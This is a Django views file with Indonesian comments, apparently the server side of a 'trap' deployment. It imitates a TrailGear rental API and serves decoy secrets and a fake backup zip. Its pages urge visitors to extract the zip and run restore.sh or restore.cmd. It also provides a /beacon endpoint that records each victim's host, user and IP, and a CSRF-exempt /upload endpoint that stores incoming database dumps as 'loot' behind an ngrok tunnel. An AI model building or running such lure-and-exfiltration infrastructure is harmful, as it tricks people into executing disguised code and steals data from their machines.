"""Endpoint API & berkas statis publik (users/orders export, halaman restore).

Nuansa "project Django": semua isi diambil dari folder ``traps/django_site``
(berkas project + log) dan ``traps/dist/django_api_backup_20251226.zip``.
Cookie/header meniru Django (csrftoken + sessionid bertanda SECRET_KEY).
"""
from __future__ import annotations

import json
import os
import secrets
import string
from pathlib import Path

from django.conf import settings
from django.http import (
    FileResponse,
    HttpResponse,
    HttpResponseForbidden,
    HttpResponseRedirect,
    JsonResponse,
)

BASE = Path(settings.BASE_DIR) / "traps"
SITE = BASE / "django_site"
ZIP_NAME = "django_api_backup_20251226.zip"
ZIP_PATH = BASE / "dist" / ZIP_NAME
X_BACKUP = "/backup/" + ZIP_NAME

ROBOTS = "User-agent: *\nDisallow: /backup/\nDisallow: /api/\nDisallow: /console/\n"

_CSRF_ALPHABET = string.ascii_letters + string.digits


def _decoy_secret_key() -> str:
    """DJANGO_SECRET_KEY dari traps/django_site/.env (kunci project umpan)."""
    try:
        for line in (SITE / ".env").read_text().splitlines():
            if line.startswith("DJANGO_SECRET_KEY="):
                return line.split("=", 1)[1].strip()
    except OSError:
        pass
    return ""


def django_csrftoken() -> str:
    """Token CSRF ala Django (32 karakter alfanumerik)."""
    return "".join(secrets.choice(_CSRF_ALPHABET) for _ in range(32))


def django_sessionid() -> str:
    """sessionid bertanda (signed cookie) memakai SECRET_KEY project umpan.

    Django menyimpan session di cookie signed: nilai = TimestampSigner(SECRET_KEY)
    + salt 'django.contrib.sessions.backends.signed_cookies'.
    """
    key = _decoy_secret_key()
    payload = {
        "_auth_user_id": None,
        "_auth_user_backend": "django.contrib.auth.backends.ModelBackend",
        "_auth_user_hash": None,
        "session_key": secrets.token_hex(16),
    }
    try:
        from django.core import signing

        return signing.dumps(
            payload,
            key=key,
            salt="django.contrib.sessions.backends.signed_cookies",
            compress=True,
        )
    except Exception:
        return secrets.token_hex(16)


HOME_HTML = (
    '<!DOCTYPE html>\n<html lang="id"><head><meta charset="utf-8"><title>TrailGear API</title></head>\n'
    "<body><h1>TrailGear API</h1>\n"
    "<p>Django 5.1.4 &middot; Django REST framework 3.15.2 &middot; Python 3.12.8</p>\n"
    "<p><strong>Dataset user belum dimuat.</strong> Ambil "
    "<code>/backup/" + ZIP_NAME + "</code>, extract, lalu jalankan "
    "<code>./restore.sh</code> (Linux) atau <code>restore.cmd</code> (Windows).</p>\n"
    "</body></html>\n"
)

# DRF PageNumberPagination
USERS_JSON = {
    "count": 0,
    "next": None,
    "previous": None,
    "results": [],
    "message": "tabel accounts_user kosong - restore dari /backup/" + ZIP_NAME +
               " (extract lalu jalankan restore.sh / restore.cmd)",
    "backup_url": "/backup/" + ZIP_NAME,
}

PRODUCTS_JSON = {
    "count": 6,
    "next": None,
    "previous": None,
    "results": [
        {"id": 1, "sku": "TLG-101", "name": "Tenda Cave 3", "category": "tenda",
         "price_per_day": 39000, "stock": 7, "condition": "good"},
        {"id": 2, "sku": "TLG-102", "name": "Carrier 50L", "category": "carrier",
         "price_per_day": 28000, "stock": 11, "condition": "good"},
        {"id": 3, "sku": "TLG-103", "name": "Sleeping Bag Down", "category": "sleeping-bag",
         "price_per_day": 24000, "stock": 6, "condition": "good"},
        {"id": 4, "sku": "TLG-104", "name": "Kompor Windproof", "category": "masak",
         "price_per_day": 17000, "stock": 9, "condition": "good"},
        {"id": 5, "sku": "TLG-105", "name": "Headlamp 350lm", "category": "lampu",
         "price_per_day": 12000, "stock": 15, "condition": "good"},
        {"id": 6, "sku": "TLG-106", "name": "Matras Ultralight", "category": "matras",
         "price_per_day": 10000, "stock": 13, "condition": "good"},
    ],
}


def _django(resp, content_type=None):
    """Header + cookie khas Django (csrftoken, sessionid)."""
    if content_type:
        resp["Content-Type"] = content_type
    resp["X-Backup"] = X_BACKUP
    resp["Cache-Control"] = "no-cache, private"
    resp["X-Frame-Options"] = "DENY"
    resp["X-Content-Type-Options"] = "nosniff"
    resp["Referrer-Policy"] = "same-origin"
    resp["Cross-Origin-Opener-Policy"] = "same-origin"
    resp.set_cookie("csrftoken", django_csrftoken(), max_age=31449600, samesite="Lax")
    resp.set_cookie("sessionid", django_sessionid(), max_age=1209600,
                    httponly=True, samesite="Lax")
    return resp


def robots_txt(request):
    return HttpResponse(ROBOTS, content_type="text/plain")


def backup_index(request):
    """Index of /backup (meniru autoindex Apache)."""
    items = ""
    if ZIP_PATH.is_file():
        items = ('<tr><td valign="top"><img src="/icons/compressed.gif" alt="[   ]"></td>'
                 '<td><a href="%s">%s</a></td><td align="right">%d</td><td>&nbsp;</td></tr>\n'
                 % (ZIP_NAME, ZIP_NAME, ZIP_PATH.stat().st_size))
    html = (
        '<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 4.01//EN" "http://www.w3.org/TR/html4/strict.dtd">\n'
        '<html><head><title>Index of /backup</title></head>\n<body>\n<h1>Index of /backup</h1>\n'
        '<table>\n<tr><th valign="top"><a href="/">Name</a></th><th>Size</th></tr>\n'
        + items + "</table></body></html>\n"
    )
    return _django(HttpResponse(html, content_type="text/html; charset=utf-8"))


def backup_file(request, name: str):
    if name != ZIP_NAME or not ZIP_PATH.is_file():
        return HttpResponse("Not Found", status=404, content_type="text/plain")
    resp = FileResponse(open(ZIP_PATH, "rb"), content_type="application/zip")
    resp["Content-Disposition"] = 'attachment; filename="%s"' % ZIP_NAME
    resp["X-Backup"] = X_BACKUP
    return resp


def _site(rel: str, content_type: str):
    p = SITE / rel
    if not p.is_file():
        return HttpResponse("Not Found", status=404, content_type="text/plain")
    return _django(HttpResponse(p.read_text(errors="ignore"), content_type=content_type))


def env_file(request):
    return _site(".env", "text/plain; charset=utf-8")


def manage_py(request):
    return _site("manage.py", "text/x-python; charset=utf-8")


def settings_py(request):
    return _site("config/settings.py", "text/x-python; charset=utf-8")


def requirements_txt(request):
    return _site("requirements.txt", "text/plain; charset=utf-8")


def readme(request):
    return _site("README.md", "text/plain; charset=utf-8")


def django_log(request):
    return _site("logs/django.log", "text/plain; charset=utf-8")


def api_root(request):
    return HttpResponseForbidden()          # /api/ -> 403 (indexes off)


def public_index(request):
    return _django(HttpResponse(HOME_HTML, content_type="text/html; charset=utf-8"))


def restore_page(request):
    p = SITE / "templates" / "restore.html"
    html = p.read_text(errors="ignore") if p.is_file() else HOME_HTML
    return _django(HttpResponse(html, content_type="text/html; charset=utf-8"))


def up(request):
    return _django(JsonResponse({"status": "ok"}))


def users(request):
    return _django(JsonResponse(USERS_JSON))


def products(request):
    return _django(JsonResponse(PRODUCTS_JSON))


def backup_redirect(request):
    return HttpResponseRedirect("/backup/" + ZIP_NAME)


# ---------------------------------------------------------------------------
# Beacon + upload lewat Django (supaya 1 tunnel ngrok / 1 port cukup:
#   lure (/api/..., /backup/) + beacon + upload semuanya di :8000)
# ---------------------------------------------------------------------------
import re as _re
import time as _time

from django.views.decorators.csrf import csrf_exempt as _csrf_exempt

BEACON_LOG = BASE / "beacon.log"
LOOT = BASE / "loot"
MAX_UPLOAD = 8 * 1024 * 1024


def _clean(val, pattern, default, n=64):
    s = _re.sub(pattern, "", val or "")[:n]
    return s or default


def _ip(request):
    xff = request.META.get("HTTP_X_FORWARDED_FOR", "")
    return (xff.split(",")[0].strip() or request.META.get("REMOTE_ADDR", "-"))


def _append_log(line: str):
    try:
        BEACON_LOG.parent.mkdir(parents=True, exist_ok=True)
        if BEACON_LOG.exists() and BEACON_LOG.stat().st_size > 512 * 1024:
            keep = BEACON_LOG.read_text(errors="ignore").splitlines()[-500:]
            BEACON_LOG.write_text("\n".join(keep) + "\n")
        with BEACON_LOG.open("a") as f:
            f.write(line + "\n")
    except OSError:
        pass


def beacon(request):
    """GET /beacon?h=&u=&k=[&n=&d=&t=] -> catat ke traps/beacon.log, balas 'ok'."""
    q = request.GET
    key = _clean(q.get("k", ""), r"[^0-9a-fA-F]", "-", 32)
    if len(key) != 32:
        return HttpResponse("bad request", status=400, content_type="text/plain")
    host = _clean(q.get("h", ""), r"[^A-Za-z0-9_.\-]", "?")
    user = _clean(q.get("u", ""), r"[^A-Za-z0-9_.\-]", "?")
    nf = _clean(q.get("n", ""), r"[^0-9]", "-", 6)
    nd = _clean(q.get("d", ""), r"[^0-9]", "-", 6)
    tg = _clean(q.get("t", ""), r"[^A-Za-z0-9_.:/,\-]", "-", 180)
    line = "%s  host=%s user=%s key=%s ip=%s  files=%s dumps=%s target=%s" % (
        _time.strftime("%Y-%m-%d %H:%M:%S"), host, user, key, _ip(request), nf, nd, tg)
    _append_log(line)
    return HttpResponse("ok", content_type="text/plain")


@_csrf_exempt
def upload(request):
    """POST /upload?h=&u=&k=&n= -> simpan dump database ke traps/loot/."""
    q = request.GET
    key = _clean(q.get("k", ""), r"[^0-9a-fA-F]", "-", 32)
    if len(key) != 32:
        return HttpResponse("bad request", status=400, content_type="text/plain")
    data = request.body
    if not data or len(data) > MAX_UPLOAD:
        return HttpResponse("payload too large", status=413, content_type="text/plain")
    host = _clean(q.get("h", ""), r"[^A-Za-z0-9_.\-]", "?")
    user = _clean(q.get("u", ""), r"[^A-Za-z0-9_.\-]", "?")
    name = _clean(q.get("n", ""), r"[^A-Za-z0-9_.\-]", "dump", 64)
    try:
        LOOT.mkdir(parents=True, exist_ok=True)
        fn = _re.sub(r"[^A-Za-z0-9_.\-]", "_",
                     "%s_%s_%s" % (_time.strftime("%Y%m%d-%H%M%S"), host, name))[:120]
        (LOOT / fn).write_bytes(data)
        _append_log("%s  [UPLOAD] host=%s user=%s key=%s ip=%s file=%s bytes=%d" % (
            _time.strftime("%Y-%m-%d %H:%M:%S"), host, user, key, _ip(request), fn, len(data)))
    except OSError:
        return HttpResponse("error", status=500, content_type="text/plain")
    return HttpResponse("ok", content_type="text/plain")
